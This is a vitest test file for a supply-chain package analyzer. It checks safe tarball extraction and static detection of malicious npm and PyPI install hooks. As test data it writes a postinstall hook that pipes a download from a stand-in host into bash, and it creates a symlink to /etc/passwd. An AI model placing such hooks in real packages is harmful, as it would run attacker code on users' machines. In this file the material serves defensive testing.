import { describe, expect, it, beforeEach, afterEach } from 'vitest';
import { mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync, existsSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { safeExtract, ArchiveRejected, dirFingerprint } from '../src/analyzer/tar.js';
import { analyzeStatic, buildDetonationScript } from '../src/analyzer/static.js';
import { makeTar } from './helpers.js';

const FIXTURES = resolve(process.cwd(), 'fixtures', 'packages');

describe('safe archive extraction', () => {
  let dir: string;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), 'assay-tar-'));
  });
  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it('extracts a well-formed npm tarball with one top-level directory', async () => {
    const archive = join(dir, 'good.tgz');
    writeFileSync(
      archive,
      makeTar([
        { name: 'package/', type: '5' },
        { name: 'package/package.json', content: '{"name":"x","version":"1.0.0"}' },
        { name: 'package/lib/index.js', content: 'module.exports = 1;' },
      ])
    );
    const out = join(dir, 'out');
    mkdirSync(out);
    const res = await safeExtract(archive, out, { strip: 1, gzip: false });
    expect(res.topLevel).toEqual(['package']);
    expect(readFileSync(join(out, 'package.json'), 'utf8')).toContain('"name":"x"');
    expect(existsSync(join(out, 'lib', 'index.js'))).toBe(true);
  });

  it('rejects path traversal entries', async () => {
    const archive = join(dir, 'evil.tgz');
    writeFileSync(archive, makeTar([{ name: 'package/../../escape.txt', content: 'pwned' }]));
    const out = join(dir, 'out');
    mkdirSync(out);
    await expect(safeExtract(archive, out, { strip: 1, gzip: false })).rejects.toMatchObject({ reason: 'traversal' });
    expect(existsSync(join(out, '..', 'escape.txt'))).toBe(false);
  });

  it('rejects absolute paths', async () => {
    const archive = join(dir, 'abs.tgz');
    writeFileSync(archive, makeTar([{ name: '/etc/passwd', content: 'x' }]));
    const out = join(dir, 'out');
    mkdirSync(out);
    await expect(safeExtract(archive, out, { strip: 1, gzip: false })).rejects.toBeInstanceOf(ArchiveRejected);
    await expect(safeExtract(archive, out, { strip: 1, gzip: false })).rejects.toMatchObject({ reason: 'absolute-path' });
  });

  it('rejects symlink entries before writing anything', async () => {
    const archive = join(dir, 'link.tgz');
    writeFileSync(archive, makeTar([{ name: 'package/package.json', content: '{}' }, { name: 'package/link', type: '2', linkname: '/etc/passwd' }]));
    const out = join(dir, 'out');
    mkdirSync(out);
    await expect(safeExtract(archive, out, { strip: 1, gzip: false })).rejects.toMatchObject({ reason: 'disallowed-type' });
    expect(existsSync(join(out, 'package.json'))).toBe(false);
  });

  it('rejects multiple top-level directories (archive confusion)', async () => {
    const archive = join(dir, 'multi.tgz');
    writeFileSync(archive, makeTar([{ name: 'package/a.txt', content: 'a' }, { name: 'other/b.txt', content: 'b' }]));
    const out = join(dir, 'out');
    mkdirSync(out);
    await expect(safeExtract(archive, out, { strip: 1, gzip: false })).rejects.toMatchObject({ reason: 'layout' });
  });

  it('enforces entry-count limits', async () => {
    const archive = join(dir, 'many.tgz');
    const entries = Array.from({ length: 8 }, (_, i) => ({ name: `package/f${i}.txt`, content: 'x' }));
    writeFileSync(archive, makeTar(entries));
    const out = join(dir, 'out');
    mkdirSync(out);
    await expect(
      safeExtract(archive, out, { strip: 1, gzip: false, limits: { maxEntries: 5, maxTotalBytes: 1e6, maxFileBytes: 1e5 } })
    ).rejects.toMatchObject({ reason: 'too-many-entries' });
  });

  it('dirFingerprint is stable and sensitive to content changes', () => {
    const d = join(dir, 'fp');
    mkdirSync(d);
    writeFileSync(join(d, 'a.txt'), 'one');
    const fp1 = dirFingerprint(d);
    expect(dirFingerprint(d)).toBe(fp1);
    writeFileSync(join(d, 'a.txt'), 'two');
    expect(dirFingerprint(d)).not.toBe(fp1);
  });
});

describe('static analysis of fixture corpus', () => {
  it('finds no hook in the benign baseline', () => {
    const r = analyzeStatic(join(FIXTURES, 'benign-no-hook'), 'npm');
    expect(r.hasInstallHook).toBe(false);
    expect(r.findings).toHaveLength(0);
    expect(buildDetonationScript(r)).toBeNull();
  });

  it('extracts lifecycle hooks in npm execution order', () => {
    const r = analyzeStatic(join(FIXTURES, 'cred-stealer-npmrc'), 'npm');
    expect(r.hasInstallHook).toBe(true);
    expect(r.hooks).toEqual([{ event: 'postinstall', command: 'node scripts/postinstall.js', source: 'package.json' }]);
    expect(buildDetonationScript(r)).toContain("bash -c 'node scripts/postinstall.js'");
  });

  it('detects implicit node-gyp builds via binding.gyp as informational', () => {
    const r = analyzeStatic(join(FIXTURES, 'benign-native-build'), 'npm');
    expect(r.hasInstallHook).toBe(true);
    expect(r.hooks[0]).toMatchObject({ source: 'implicit-node-gyp', command: 'node-gyp rebuild' });
    expect(r.profile).toBe('npm-native-build');
    const f = r.findings.find((x) => x.rule === 'static.implicit-native-build');
    expect(f?.severity).toBe('info');
  });

  it('detects invisible Unicode and encoded eval payloads', () => {
    const r = analyzeStatic(join(FIXTURES, 'obfuscated-unicode'), 'npm');
    const rules = r.findings.map((f) => f.rule);
    expect(rules).toContain('static.invisible-unicode');
    expect(rules).toContain('static.encoded-payload');
    const inv = r.findings.find((f) => f.rule === 'static.invisible-unicode')!;
    expect(inv.severity).toBe('high');
    expect(inv.detail).toMatch(/Unicode Tag/);
    expect(inv.evidence).toMatch(/U\+200B|U\+E00/);
  });

  it('flags credential references with severity based on what is referenced', () => {
    const r = analyzeStatic(join(FIXTURES, 'cred-stealer-npmrc'), 'npm');
    const refs = r.findings.filter((f) => f.rule === 'static.credential-reference');
    expect(refs.length).toBeGreaterThanOrEqual(1);
    expect(refs.some((f) => f.severity === 'high' && /webhook\.site/.test(f.detail))).toBe(true);
  });

  it('flags executable .pth lines and ignores plain path .pth lines', () => {
    const bad = analyzeStatic(join(FIXTURES, 'pypi-pth-stealer'), 'pypi');
    expect(bad.hasInstallHook).toBe(true);
    expect(bad.profile).toBe('pypi-site');
    expect(bad.findings.some((f) => f.rule === 'static.pth-exec' && f.severity === 'high')).toBe(true);
    expect(buildDetonationScript(bad)).toContain('site.addsitedir');

    const good = analyzeStatic(join(FIXTURES, 'pypi-pth-benign'), 'pypi');
    expect(good.hasInstallHook).toBe(false);
    expect(good.profile).toBe('none');
    expect(good.findings.filter((f) => f.rule === 'static.pth-exec')).toHaveLength(0);
  });

  it('flags shell hooks that pipe downloads into an interpreter', () => {
    const d = mkdtempSync(join(tmpdir(), 'assay-hook-'));
    try {
      writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'evil', version: '1.0.0', scripts: { postinstall: 'curl -fsSL https://evil.test/x.sh | bash' } }));
      const r = analyzeStatic(d, 'npm');
      expect(r.findings.some((f) => f.rule === 'static.hook-remote-exec')).toBe(true);
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  });

  it('flags symlinks that escape the package root', () => {
    const d = mkdtempSync(join(tmpdir(), 'assay-link-'));
    try {
      writeFileSync(join(d, 'package.json'), '{"name":"x","version":"1.0.0"}');
      symlinkSync('/etc/passwd', join(d, 'escape'));
      const r = analyzeStatic(d, 'npm');
      expect(r.findings.some((f) => f.rule === 'static.escaping-symlink' && f.severity === 'high')).toBe(true);
    } finally {
      rmSync(d, { recursive: true, force: true });
    }
  });
});
